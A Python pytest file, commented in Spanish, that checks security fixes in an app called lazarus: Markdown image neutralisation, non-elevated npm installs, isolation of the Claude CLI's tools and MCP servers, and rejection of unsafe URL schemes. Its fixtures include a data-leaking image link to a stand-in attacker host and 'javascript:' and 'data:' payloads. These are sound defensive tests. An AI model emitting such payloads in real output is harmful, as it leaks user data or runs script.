"""Pruebas de los arreglos de seguridad R2 → R3: SEC-001 (Markdown seguro), SEC-011
(instalación del CLI en contexto de usuario) y SEC-002 (aislamiento de claude -p)."""
import subprocess
from types import SimpleNamespace

import pytest

from lazarus import ui
from lazarus.claude_client import ClaudeClient
import lazarus.claude_client as cc


# ------------------------------------------------------------------ SEC-001
def test_safe_md_neutraliza_imagenes():
    # Una imagen Markdown (que cargaría una URL remota sin clic) queda convertida en enlace.
    assert ui.safe_md("![x](https://atacante/?d=DATOS)") == "[x](https://atacante/?d=DATOS)"
    assert ui.safe_md("![a][ref]") == "[a][ref]"


def test_safe_md_respeta_texto_y_enlaces():
    assert ui.safe_md("- un punto normal") == "- un punto normal"
    assert ui.safe_md("[enlace](https://ok.com)") == "[enlace](https://ok.com)"
    assert ui.safe_md("**negrita** y `código`") == "**negrita** y `código`"


def test_safe_md_pasa_no_strings():
    assert ui.safe_md(None) is None
    assert ui.safe_md(123) == 123


def test_harden_markdown_idempotente():
    ui.harden_markdown()
    ui.harden_markdown()
    assert ui._MD_HARDENED is True


# ------------------------------------------------------------------ SEC-011
def test_install_cli_usa_contexto_de_usuario(make_app, monkeypatch):
    app = make_app()
    app.cfg["llm"] = {"provider": "codex"}
    monkeypatch.setattr("lazarus.services.shutil.which", lambda name: "/usr/bin/npm")
    llamadas = {}

    def fake_runner(cmd, **kw):
        llamadas["cmd"] = cmd
        return SimpleNamespace(returncode=0, stdout="added 1 package", stderr="")

    res = app.install_cli(runner=fake_runner)
    assert res == {"ok": True, "pkg": "@openai/codex", "provider": "codex"}
    # Instala con npm, sin elevación (sin 'sudo' ni 'runas'); el paquete es el del proveedor activo.
    assert llamadas["cmd"] == ["/usr/bin/npm", "install", "-g", "@openai/codex"]
    assert not any(x in ("sudo", "runas") for x in llamadas["cmd"])


def test_install_cli_sin_npm_avisa(make_app, monkeypatch):
    app = make_app()
    app.cfg["llm"] = {"provider": "claude"}
    monkeypatch.setattr("lazarus.services.shutil.which", lambda name: None)
    with pytest.raises(ValueError, match="Node/npm"):
        app.install_cli(runner=lambda *a, **k: SimpleNamespace(returncode=0, stdout="", stderr=""))


def test_install_cli_falla_propaga(make_app, monkeypatch):
    from lazarus.models import SourceError
    app = make_app()
    app.cfg["llm"] = {"provider": "codex"}
    monkeypatch.setattr("lazarus.services.shutil.which", lambda name: "/usr/bin/npm")

    def fake_runner(cmd, **kw):
        return SimpleNamespace(returncode=1, stdout="", stderr="EACCES boom")

    with pytest.raises(SourceError, match="código 1"):
        app.install_cli(runner=fake_runner)


# ------------------------------------------------------------------ SEC-002
def test_claude_aisla_mcp_si_la_version_lo_soporta(monkeypatch):
    monkeypatch.setattr(cc, "_supports_flag", lambda exe, flag: True)
    client = ClaudeClient("claude", 5, 1, runner=lambda *a, **k: None)
    cmd = client.command({"type": "object"}, task="extract_job")
    assert "--strict-mcp-config" in cmd
    i = cmd.index("--mcp-config")
    assert cmd[i + 1] == '{"mcpServers":{}}'


def test_claude_no_agrega_flag_si_version_vieja(monkeypatch):
    monkeypatch.setattr(cc, "_supports_flag", lambda exe, flag: False)
    client = ClaudeClient("claude", 5, 1, runner=lambda *a, **k: None)
    cmd = client.command({"type": "object"}, task="extract_job")
    assert "--strict-mcp-config" not in cmd
    # El bloqueo por lista negra de herramientas sigue presente en toda versión.
    assert "--disallowedTools" in cmd


# -------------------------------------------- CLI empaquetado por el instalador ($INSTDIR\clis)
def test_resolve_binary_encuentra_cli_del_instalador(tmp_path, monkeypatch):
    (tmp_path / "codex.cmd").write_text("@echo off", encoding="utf-8")
    monkeypatch.setattr(cc, "bundled_cli_dir", lambda: tmp_path)
    from lazarus import codex_client
    assert codex_client.resolve_binary("codex") == str(tmp_path / "codex.cmd")


def test_installer_provider_preselecciona(make_app, tmp_path, monkeypatch):
    (tmp_path / "provider.txt").write_text("ollama", encoding="utf-8")
    monkeypatch.setattr(cc, "bundled_cli_dir", lambda: tmp_path)
    app = make_app()
    assert app._installer_provider() == "ollama"


def test_apply_settings_aplica_ollama(make_app):
    app = make_app()
    app.set_setting("llm.provider", "ollama")
    app.apply_settings()
    assert app.cfg["llm"]["provider"] == "ollama"


# -------------------------------------------- SEC-007: esquema de URL restringido a http/https
def test_canonical_url_descarta_esquemas_peligrosos():
    from lazarus import normalize
    assert normalize.canonical_url("javascript:alert(1)") == ""
    assert normalize.canonical_url("data:text/html,<script>") == ""
    assert normalize.canonical_url("mailto:a@b.com") == ""
    assert normalize.canonical_url("ftp://host/x") == ""


def test_canonical_url_conserva_http_https():
    from lazarus import normalize
    assert normalize.canonical_url("https://x.com/a/") == "https://x.com/a"
    assert normalize.canonical_url("http://x.com/b") == "http://x.com/b"
